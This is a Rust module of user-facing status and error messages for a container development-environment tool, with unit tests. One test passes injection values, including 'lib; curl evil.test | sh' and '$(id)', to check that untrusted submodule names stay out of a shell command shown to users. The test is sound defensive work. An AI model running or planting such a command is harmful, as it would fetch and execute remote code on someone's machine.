//! What people read while something happens to an environment. All of it is here, so that it sounds
//! the same everywhere.
//!
//! - What goes on has the form `Cloning …`, and what is done is a fact: `Cloned …`. Clients write
//!   times and sizes behind it.
//! - Names of files, images and commands are as they are, without quotes.
//! - A step ends without a full stop. An error is a sentence: what is true, and then what follows
//!   from it.

use crate::git::{Address, Trouble};
use crate::needs::Language;
use std::fmt::Display;
use wci_api::environments::{Call, LeftOut, Login, Missing, Need, NeedKind, Program, Reason};

pub fn cloning(address: &Address) -> String {
    format!("Cloning {}", address.for_people())
}

pub fn cloned(address: &Address, branch: Option<&str>) -> String {
    let branch = branch.map(|branch| format!(", branch {branch}")).unwrap_or_default();
    format!("Cloned {}{branch}", address.for_people())
}

/// The project opens anyway. What to type is for later, when somebody wants to have it after all.
pub fn without_submodule(folder: &str, trouble: &Trouble) -> String {
    let why = match trouble.reason {
        Some(Reason::Login) => "its repository is private and was not allowed, or does not exist",
        Some(Reason::Network) => "its server cannot be reached",
        _ => &trouble.text,
    };
    // A stranger has chosen the name, and people copy what is here into a shell.
    let is_plain = |letter: char| letter.is_ascii_alphanumeric() || "/._-".contains(letter);
    let is_safe = !folder.starts_with('-') && folder.chars().all(is_plain);
    let only = if is_safe { format!(" {folder}") } else { String::new() };
    format!(
        "{folder} is empty, because {why}. It is a submodule: to try again, type \
         git submodule update --init{only} in a terminal."
    )
}

pub fn not_cloned(address: &Address, login: Option<&Login>, trouble: &Trouble) -> String {
    let (host, repository) = (address.host(), address.path());
    let people = address.for_people();
    match (trouble.reason, login) {
        (Some(Reason::Login), Some(Login { username, .. })) => format!(
            "{host} does not show {repository} to {username}. It does not exist, or {username} \
             may not see it."
        ),
        (Some(Reason::Login), None) if address.uses_ssh() => format!(
            "{host} does not show {repository} without an SSH key that it knows. With an address \
             that begins with https://, you can log in."
        ),
        (Some(Reason::Login), None) => format!(
            "{host} does not show {repository} without a login. It is private, or it does not \
             exist."
        ),
        (Some(Reason::Branch), _) if address.folder.is_some() => format!("{}.", trouble.text),
        (Some(Reason::Branch), _) => {
            let branch = address.branch.as_deref().unwrap_or_default();
            format!("There is no branch {branch} in {people}.")
        }
        (Some(Reason::Network), _) => {
            format!("{host} cannot be reached. Git says: {}", trouble.text)
        }
        (None | Some(Reason::Changed | Reason::Unknown), _) => {
            format!("Git could not clone {people}. It says: {}", trouble.text)
        }
    }
}

/// `package.json: Node.js` or `.nvmrc: Node.js 22`
pub fn language(file: &str, language: &Language, version: Option<&str>) -> String {
    let version = version.map(|version| format!(" {version}")).unwrap_or_default();
    format!("{file}: {}{version}", language.name)
}

/// `Dockerfile: the tools of its first stage, python:3.13-slim, and Node.js`
pub fn dockerfile(file: &str, image: &str, others: &[&str]) -> String {
    let others = match others {
        [] => String::new(),
        others => format!(", and {}", list(others)),
    };
    format!("{file}: the tools of its first stage, {image}{others}")
}

/// `compose.yaml: web, api and db. You work next to them, with Python and Node.js`
pub fn beside(file: &str, services: &[&str], languages: &[&str]) -> String {
    let them = if services.len() == 1 { "it" } else { "them" };
    let tools = match languages {
        [] => String::new(),
        languages => format!(", with {}", list(languages)),
    };
    format!("{file}: {}. You work next to {them}{tools}", list(services))
}

/// `compose.yaml: web and db`
pub fn only_runs(file: &str, services: &[&str]) -> String {
    format!("{file}: {}", list(services))
}

pub fn no_compose_file(name: &str) -> String {
    format!("{name} has no Compose file and no .cauldron, so nothing says what to run")
}

/// `.cauldron: node:26. You work next to db and mail`
pub fn own_file(file: &str, image: &str, services: &[&str]) -> String {
    match services {
        [] => format!("{file}: {image}"),
        services => format!("{file}: {image}. You work next to {}", list(services)),
    }
}

/// `web, api and db`
fn list(names: &[&str]) -> String {
    match names {
        [] => "nothing".into(),
        [only] => only.to_string(),
        [others @ .., last] => format!("{} and {last}", others.join(", ")),
    }
}

/// For a repository with many projects.
pub fn samples(count: usize) -> String {
    format!(
        "{count} folders with a project of their own, so this gets Debian with Git. To work on one of \
         them, open the address of its folder"
    )
}

/// For an empty project.
pub fn chosen(languages: &[&str]) -> String {
    match languages {
        [] => "Debian with Git".into(),
        _ => format!("The tools of {}", list(languages)),
    }
}

pub const NO_LANGUAGE: &str = "Nothing here says what it needs, so it gets Debian with Git";

pub fn downloading(image: &str) -> String {
    format!("Downloading {image}")
}

pub fn downloaded(image: &str) -> String {
    format!("Downloaded {image}")
}

pub fn not_newer(image: &str, reason: &str) -> String {
    format!("Could not look for a newer {image}: {reason}")
}

pub fn is_here(image: &str) -> String {
    format!("{image} is already here")
}

pub fn no_image(image: &str) -> String {
    format!("There is no image {image}.")
}

pub fn no_login(image: &str) -> String {
    format!("{image} cannot be had without a login. It is private, or it does not exist.")
}

pub fn starting(name: &str) -> String {
    format!("Starting {name}")
}

pub fn runs(name: &str) -> String {
    format!("{name} runs")
}

pub fn reads(file: Option<&str>) -> String {
    format!("Reading {}", file.unwrap_or("the Compose file"))
}

/// How the container to work in is called.
pub fn container(name: &str) -> String {
    wci_compose::load::cauldron::container(name)
}

/// The image that is built for that container. Docker does not take capital letters there.
pub fn image(name: &str) -> String {
    container(name).to_lowercase()
}

// --- What a container does right now, in a list with all of them.

pub const WAITS: &str = "waits";
pub const NOT_STARTED: &str = "not started";
pub const PREPARES_BUILD: &str = "prepares the build";
pub const SAVES_IMAGE: &str = "saves the image";
pub const BUILD_FAILED: &str = "build failed";
pub const HAS_NO_IMAGE: &str = "no image";
pub const STARTS: &str = "starts";
pub const NOT_READY: &str = "started, not ready yet";
pub const RUNS: &str = "runs";
pub const HEALTHY: &str = "healthy";
pub const FINISHED: &str = "finished";
pub const STOPS: &str = "stops";
pub const STOPPED: &str = "stopped";
pub const PAUSED: &str = "paused";
pub const REMOVED: &str = "removed";
/// Of the container to work in. The files are in a volume.
pub const ONLY_FILES: &str = "only its files are left";
pub const READY: &str = "ready";

/// It will be, as soon as its image is there. The others come first.
pub const NOT_PREPARED: &str = "not prepared yet";
pub const BY_HAND: &str = "starts by hand";

pub fn waits_for(names: &[String]) -> String {
    let names: Vec<&str> = names.iter().map(String::as_str).collect();
    format!("waits for {}", list(&names))
}

/// `reason` is what its health check has said last.
pub fn not_ready(reason: Option<&str>) -> String {
    let reason = reason.map(|reason| format!(": {reason}")).unwrap_or_default();
    format!("{NOT_READY}{reason}")
}

pub fn unhealthy(reason: Option<&str>) -> String {
    let reason = reason.map(|reason| format!(": {reason}")).unwrap_or_default();
    format!("runs, but its health check fails{reason}")
}

pub fn needs_file(file: &str) -> String {
    format!("needs {file}")
}

pub fn row_downloading(image: &str) -> String {
    format!("downloading {image}")
}

/// `step 5 of 8: npm ci`
pub fn step(number: usize, total: usize, what: &str) -> String {
    format!("step {number} of {total}: {what}")
}

/// `step 5 of 8 failed: npm ci`
pub fn step_failed(number: usize, total: usize, what: &str) -> String {
    format!("step {number} of {total} failed: {what}")
}

/// `Built in 18 s, 214 MB.`
pub fn built_in(milliseconds: u64, bytes: u64) -> String {
    format!("Built in {}, {} MB.", time(milliseconds), bytes.div_ceil(1_000_000))
}

fn time(milliseconds: u64) -> String {
    let seconds = milliseconds.div_ceil(1000);
    match (seconds / 60, seconds % 60) {
        (0, _) if milliseconds < 10_000 => {
            format!("{}.{} s", milliseconds / 1000, milliseconds % 1000 / 100)
        }
        (0, seconds) => format!("{seconds} s"),
        (minutes, seconds) => format!("{minutes} min {seconds} s"),
    }
}

/// Why a program is not there any more.
pub fn ended(code: i64, is_out_of_memory: bool) -> String {
    let signal = match code {
        137 if is_out_of_memory => return "out of memory".into(),
        129 => "SIGHUP",
        130 => "SIGINT",
        131 => "SIGQUIT",
        132 => "SIGILL",
        134 => "SIGABRT",
        136 => "SIGFPE",
        137 => "SIGKILL",
        139 => "SIGSEGV",
        143 => "SIGTERM",
        code => return format!("ended with code {code}"),
    };
    format!("was ended by {signal}")
}

pub fn starts_again(reason: &str) -> String {
    format!("{reason}, and starts again")
}

/// `needs STRIPE_KEY and ~/.aws`
pub fn needs(names: &[String]) -> String {
    let names: Vec<&str> = names.iter().map(String::as_str).collect();
    format!("needs {}", list(&names))
}

/// `compose.yaml needs .env, which is not there. There is a .env.example.`
pub fn missing(configuration: &str, missing: &Missing) -> String {
    let Missing { file, example } = missing;
    let example = example.as_ref().map(|example| format!(" There is a {example}."));
    let example = example.unwrap_or_default();
    format!("{configuration} needs {file}, which is not there.{example}")
}

/// The file is there now, but it still has to be filled in.
pub fn still_example(missing: &Missing) -> String {
    let Missing { file, example } = missing;
    let example = example.as_deref().unwrap_or("its example");
    format!("{file} is still the same as {example}, where some values are empty.")
}

/// `npm ci in web`
pub fn command(command: &str, folder: &str) -> String {
    match folder {
        "" => command.into(),
        folder => format!("{command} in {folder}"),
    }
}

/// `initializeCommand: mkdir data`
pub fn runs_first(command: &str) -> String {
    format!("Before the container: {command}")
}

pub fn first_failed(command: &str, problem: &str) -> String {
    format!(
        "{command} did not work: {problem}. It was written for a PC, and ran in a container of its own instead."
    )
}

/// Without what it wrote, because this stays, and nobody knows what is in there.
pub fn part_failed(command: &str) -> String {
    format!("{command}, which does not work in a container")
}

pub fn runs_command(command: &str) -> String {
    format!("runs {command}")
}

const REST: &str = " Everything else works.";

/// The first problem is often the reason for the second one.
pub fn after_that(first: &str, second: &str) -> String {
    format!("{first} After that, {}", second.trim_end_matches(REST))
}

pub fn command_failed(command: &str, code: i64) -> String {
    format!("{command} ended with code {code}.{REST}")
}

/// `npm run migrate did not run, because db does not. Everything else works.`
pub fn did_not_run(commands: &[&str], service: &str) -> String {
    format!("{} did not run, because {service} does not.{REST}", list(commands))
}

/// `pip install -e . in api is left out, because the image has no python3`
pub fn left_out(command: &str, program: &str) -> String {
    format!("{command} is left out, because the image has no {program}")
}

/// `runs, and its setup waits for db`
pub fn setup_waits_for(services: &[String]) -> String {
    format!("{RUNS}, and its setup {}", waits_for(services))
}

/// The name of a program, or what somebody would type to start it.
pub fn program(program: &Program) -> &str {
    let command = || match &program.command {
        Call::Shell(line) => line,
        Call::Words(words) => words.first().map_or("", String::as_str),
    };
    program.name.as_deref().unwrap_or_else(command)
}

pub fn command_not_started(command: &str, reason: &str) -> String {
    format!("{command} could not start: {reason}.{REST}")
}

pub fn services(names: &[String]) -> String {
    let names: Vec<&str> = names.iter().map(String::as_str).collect();
    format!("Starting {}", list(&names))
}

pub fn services_run(names: &[String]) -> String {
    let names: Vec<&str> = names.iter().map(String::as_str).collect();
    format!("{} {}", list(&names), if names.len() == 1 { "runs" } else { "run" })
}

pub fn services_failed(names: &[String]) -> String {
    let names: Vec<&str> = names.iter().map(String::as_str).collect();
    let does = if names.len() == 1 { "does" } else { "do" };
    format!("{} {does} not run.", list(&names))
}

/// There is no image with the tools that the project wants, so it gets another one.
pub fn instead(image: &str, reason: &str) -> String {
    format!("The image failed, so this is {image}: {reason}")
}

/// `Adding node and git, from ghcr.io/devcontainers/features`
pub fn adding(features: &[String]) -> String {
    let mut places: Vec<(&str, Vec<&str>)> = Vec::new();
    for feature in features {
        let (place, name) = feature.rsplit_once('/').unwrap_or(("", feature));
        match places.iter_mut().find(|(other, _)| *other == place) {
            Some((_, names)) => names.push(name),
            None => places.push((place, vec![name])),
        }
    }
    let each =
        places.iter().map(|(place, names)| match place.starts_with(['/']) || place.is_empty() {
            true => format!("{} from the environment", list(names)),
            false => format!("{} from {place}", list(names)),
        });
    format!("Adding {}", each.collect::<Vec<_>>().join(", "))
}

/// One that Cauldron has built for a project.
pub const ITS_IMAGE: &str = "its image";

/// Where it comes from stands on the page of the project.
pub fn adds(feature: &str) -> String {
    format!("adding {}", feature.rsplit('/').next().unwrap_or(feature))
}

pub fn added(features: &[String]) -> String {
    adding(features).replacen("Adding", "Added", 1)
}

/// Nothing can run in this tab then. See `NO_ROOM` for the part of a message that says so.
pub const HAS_NO_ROOM: &str = "The browser gives this tab no more memory";

pub fn without_features(reason: &str) -> String {
    let reason = reason.trim_end_matches('.');
    format!("{reason}, so no feature was added.")
}

/// `others` need this feature.
pub fn without_feature(reason: &str, others: &[String]) -> String {
    let reason = reason.trim_end_matches('.');
    if others.is_empty() {
        return format!("{reason}.");
    }
    let others: Vec<&str> = others.iter().map(|other| short_name(other)).collect();
    let are = if others.len() == 1 { "is" } else { "are" };
    format!("{reason}, so {} {are} missing too.", list(&others))
}

/// `node:1`. The page has its full name in another place.
fn short_name(feature: &str) -> &str {
    feature.rsplit('/').next().unwrap_or(feature)
}

pub fn script_failed(feature: &str, code: &str) -> String {
    format!("{} failed with code {code}", short_name(feature))
}

/// Its script said that all is well, but none of its folders is there.
pub fn not_installed(feature: &str) -> String {
    format!("Feature {} was not installed", short_name(feature))
}

/// `/opt/one and /opt/two are missing`
pub fn missing_folders(folders: &[String]) -> String {
    let folders: Vec<&str> = folders.iter().map(String::as_str).collect();
    let are = if folders.len() == 1 { "is" } else { "are" };
    format!("{} {are} missing", list(&folders))
}

pub fn no_such_feature(name: &str) -> String {
    format!("{name} is neither in a registry nor in the environment")
}

pub fn no_feature_in(name: &str, file: &str) -> String {
    format!("{name} has no {file}")
}

pub fn not_valid(name: &str, file: &str, error: &impl Display) -> String {
    format!("{file} of {name} is not valid JSON: {error}")
}

pub fn many_features(most: usize) -> String {
    format!("These are more than {most} features")
}

pub fn features_in_a_circle(names: &[&str]) -> String {
    format!("{} each want to come after another one of them", list(names))
}

/// `Making the image to work in from python:3.13-slim and node:24-slim`
pub fn building(images: &[String]) -> String {
    let images: Vec<&str> = images.iter().map(String::as_str).collect();
    format!("Making the image to work in from {}", list(&images))
}

pub fn built(images: &[String]) -> String {
    let images: Vec<&str> = images.iter().map(String::as_str).collect();
    format!("Made the image to work in from {}", list(&images))
}

// --- The most important thing about an environment, for a list of them.

/// `is made: step 4 of 5`, from what happens to one of its containers.
pub fn is_made(row: Option<&str>) -> String {
    // Which program it is does not fit into a list.
    let row = row.map(|text| match text.split_once(": ") {
        Some((step, _)) if step.starts_with("step ") => step,
        _ => text,
    });
    row.map_or("is made".into(), |text| format!("is made: {text}"))
}

pub const IS_REMOVED: &str = "is removed";

/// `api: ended with code 1`
pub fn of_container(name: &str, text: &str) -> String {
    format!("{name}: {text}")
}

pub fn volume_of_others(volume: &str) -> String {
    format!("The volume {volume} belongs to another environment. Copy it first")
}

pub fn not_from_files(source: &str) -> String {
    format!("cannot mount {source}: an environment can only mount its own files and volumes")
}

pub fn leaves_out(LeftOut { from, parts }: &LeftOut) -> String {
    format!("Cauldron leaves this out of {from}: {}", parts.join(", "))
}

/// The project is only one folder of a repository, and the rest is around it.
pub fn part_elsewhere(folder: &str) -> String {
    format!("the folder {folder}, because the environment is only a part of its repository")
}

pub fn not_theirs(labels: &str) -> String {
    format!("Only Cauldron can give labels such as {labels}")
}

pub fn taken(name: &str, new: &str) -> String {
    format!("There is already a {name}, so this one is {new}")
}

/// What an earlier project has left is from the same repository.
pub fn has_data(name: &str) -> String {
    format!("{name} has the data that the {name} before it has left")
}

pub fn no_need(name: &str, need: &str) -> String {
    format!("Nothing in {name} says that it could use {need}")
}

/// Only the names. Everybody can read what an operation says.
pub fn has_passwords(name: &str, variables: &[&String]) -> String {
    let variables = variables.iter().map(|name| name.as_str()).collect::<Vec<_>>();
    format!("The .env of {name} has the {} of its earlier data now", list(&variables))
}

pub fn left_by_others(name: &str, new: &str) -> String {
    format!("There is data of an earlier {name} from another place, so this one is {new}")
}

pub fn is_taken(name: &str) -> String {
    format!("There is already a {name}. Choose another name.")
}

pub fn without_files(name: &str) -> String {
    format!("{name} has no files yet. Open it first.")
}

pub fn uses_files(container: &str) -> String {
    format!(
        "The container {container} uses its files, and somebody has made it by hand. Remove it first."
    )
}

pub fn invalid_name(name: &str) -> String {
    format!(
        "{name} is not a possible name. It has to begin with a letter or a digit, and only \
         letters, digits and the characters . _ - can follow."
    )
}

pub fn no_template(id: &str) -> String {
    format!("There is no template {id}.")
}

pub fn no_reference(image: &str) -> String {
    format!("{image} is not the name of an image.")
}

pub fn unknown(name: &str) -> String {
    format!("There is no environment {name}.")
}

/// `shop needs STRIPE_KEY (Test key from dashboard.stripe.com) and ~/.aws, and they are not here.`
pub fn lacks(name: &str, needs: &[&Need]) -> String {
    let each = needs.iter().map(|need| match &*need.why {
        "" => need.name.clone(),
        why => format!("{} ({why})", need.name),
    });
    let each: Vec<String> = each.collect();
    let each: Vec<&str> = each.iter().map(String::as_str).collect();
    let are = if each.len() == 1 { "it is" } else { "they are" };
    let mut text = format!("{name} needs {}, and {are} not here.", list(&each));
    if needs.iter().any(|need| need.kind == NeedKind::Variable) {
        text += " Variables can be in .env.";
    }
    text
}

pub fn no_container(name: &str, container: &str) -> String {
    format!("{name} has no container {container}.")
}

/// A nested volume still belongs to `root`, and the container has another user.
pub fn not_given(folder: &str, reason: &str) -> String {
    format!("The volumes in {folder} could not be given to the user of the container: {reason}")
}

/// Somebody has written the label into a Compose file.
pub fn belongs_to_compose(name: &str) -> String {
    format!("{name} is a service of a Compose file. `cauldron compose up` makes it again.")
}

/// In the row of a project.
pub const FILES_GONE: &str = "its files are gone";

pub fn files_gone(name: &str) -> String {
    format!(
        "The files of {name} are gone. Its containers still run, but nobody can change it or make them again. Remove it, and get it again from where it came. Its data stays."
    )
}

pub fn no_files(name: &str) -> String {
    format!("Nobody knows where the files of {name} are.")
}

pub fn login_shell_slow(shell: &str, seconds: u64, files: &str) -> String {
    format!(
        "{shell} was not ready after {seconds} seconds, so the commands run without its \
         variables. Something in {files} may wait or ask."
    )
}

pub fn login_shell_ended(shell: &str, files: &str) -> String {
    format!(
        "{shell} ended before it could say its variables, so the commands run without them. \
         Something in {files} may end it."
    )
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn says_what_is_in_a_compose_file() {
        let services = ["web", "api", "db"];
        for (count, languages, text) in [
            (
                3,
                &["Python", "Node.js"][..],
                "c: web, api and db. You work next to them, with Python and Node.js",
            ),
            (2, &[], "c: web and api. You work next to them"),
            (1, &["Go"], "c: web. You work next to it, with Go"),
        ] {
            assert_eq!(beside("c", &services[..count], languages), text);
        }
        assert_eq!(
            dockerfile("d", "ruby:3", &["Node.js"]),
            "d: the tools of its first stage, ruby:3, and Node.js"
        );
    }

    #[test]
    fn says_how_long_and_how_large() {
        for (milliseconds, bytes, text) in [
            (340, 1, "Built in 0.3 s, 1 MB."),
            (9_999, 213_400_000, "Built in 9.9 s, 214 MB."),
            (17_300, 0, "Built in 18 s, 0 MB."),
            (59_100, 0, "Built in 1 min 0 s, 0 MB."),
            (125_000, 0, "Built in 2 min 5 s, 0 MB."),
        ] {
            assert_eq!(built_in(milliseconds, bytes), text);
        }
        assert_eq!(is_made(Some("step 4 of 5: npm ci")), "is made: step 4 of 5");
        assert_eq!(is_made(Some("downloading node:24")), "is made: downloading node:24");
        assert_eq!(is_made(None), "is made");
    }

    #[test]
    fn says_why_a_program_has_ended() {
        assert_eq!(ended(1, false), "ended with code 1");
        assert_eq!(ended(143, false), "was ended by SIGTERM");
        assert_eq!(ended(137, true), "out of memory");
        assert_eq!(ended(0, true), "ended with code 0");
    }

    #[test]
    fn the_name_of_a_submodule_does_not_get_into_a_command() {
        let trouble = Trouble { reason: Some(Reason::Login), text: String::new() };
        let said = without_submodule("libs/ui-kit", &trouble);
        assert!(said.ends_with("type git submodule update --init libs/ui-kit in a terminal."));
        for name in ["lib; curl evil.test | sh", "$(id)", "--help", "a b"] {
            let said = without_submodule(name, &trouble);
            assert!(said.ends_with("type git submodule update --init in a terminal."), "{said}");
        }
    }
}
